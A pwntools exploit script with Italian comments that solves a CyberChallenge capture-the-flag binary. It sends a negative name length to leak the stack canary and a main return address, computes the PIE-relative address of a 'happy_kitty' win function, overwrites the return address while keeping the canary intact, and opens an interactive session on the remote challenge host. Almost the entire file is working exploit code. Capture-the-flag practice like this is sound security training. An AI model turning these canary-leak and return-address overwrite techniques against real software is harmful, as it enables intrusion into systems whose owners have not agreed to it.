#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template wyk
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'wyk')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("kitty.challs.cyberchallenge.it", 38208)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Full RELRO
# Stack:      Canary found
# NX:         NX enabled
# PIE:        PIE enabled
# Stripped:   No

first_byte_canary_offset = 25    

payload = flat(
    b"A"*first_byte_canary_offset
)

io = start()

print(io.recvuntil(b"> How long is your name? ").decode())

io.sendline(b"-1")

print(io.recvuntil(b"> What is your name? ").decode())

io.send(payload)

io.recvuntil(b"A"*first_byte_canary_offset)

canary_raw = io.recv(7)

canary = b"\x00" + canary_raw


print(f"Il canarino è {hex(u64(canary))} ed è lungo {len(canary)}")


#############   Seconda iterazione    #####################


offset_canary_rbp = 24+8+8      # 24 byte di name, 8 byte del canarino, 8 byte rbp

payload = flat(
    b'A'*offset_canary_rbp,
)

io.recvuntil(b"> How long is your name? ")

io.sendline(b"-1")

print(io.recvuntil(b"> What is your name? ").decode())

io.send(payload)


io.recvuntil(b'A'*offset_canary_rbp)

main_addr = io.recv(6)      # Indirizzi da 8 byte, ma i due byte iniziali (finali in little endian) sono \x00 

main_int = u64(main_addr.ljust(8,b"\x00"))

print(f"Il main sta a {hex(main_int)}")

#############   Terza iterazione    #####################


happy_kitty_addr_offset = exe.sym['happy_kitty']
main_ret_from_chall_offset = 0x0000000000014E4


new_return = main_int + (happy_kitty_addr_offset-main_ret_from_chall_offset) # Aggiungo al punto di ritorno del main la distanza tra la funziona di win e l'offset del punto di ritorno del main


payload = flat(
    b"A"*24,
    canary,
    b"A"*8,
    new_return
)

print(f"Payload lungo {len(payload)}")

io.recvuntil(b"> How long is your name? ")

io.sendline(b"-1")

print(io.recvuntil(b"> What is your name? ").decode())

io.send(payload)


#############   Qaurta iterazione    #####################

io.recvuntil(b"> How long is your name? ")

io.sendline(b"100")


io.interactive()

